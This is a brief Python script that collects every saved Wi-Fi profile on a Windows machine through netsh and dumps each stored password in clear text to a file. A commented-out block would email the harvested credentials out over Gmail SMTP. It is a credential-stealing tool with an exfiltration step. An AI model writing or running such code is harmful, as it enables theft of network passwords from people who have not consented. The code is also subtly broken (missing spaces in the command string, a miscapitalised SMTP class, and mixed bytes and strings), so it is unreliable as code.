import subprocess, smtplib, re

command1 = 'netsh wlan show profile'
networks = subprocess.check_output (command1,shell=True)
networks_list = re.findall('(?:Profile\s*:\s)(.*)' , networks)

final_output = ""
for network in networks_list:
    command2 = "netsh wlan show profile" +network + "key = clear"
    one_netork_result = subprocess.check_output(command2, shell=True)
    final_output += one_netork_result

# Email to yourself

    
#server = smtplib.smtp("smtp.gmail.com", 587)
#server.starttls()
#server.login(my_email, password)
#server.sendmail(my_email, my_email, final_output)
#server.quit()

file = open("text.txt",'w')
file.write(final_output)
file.close()
 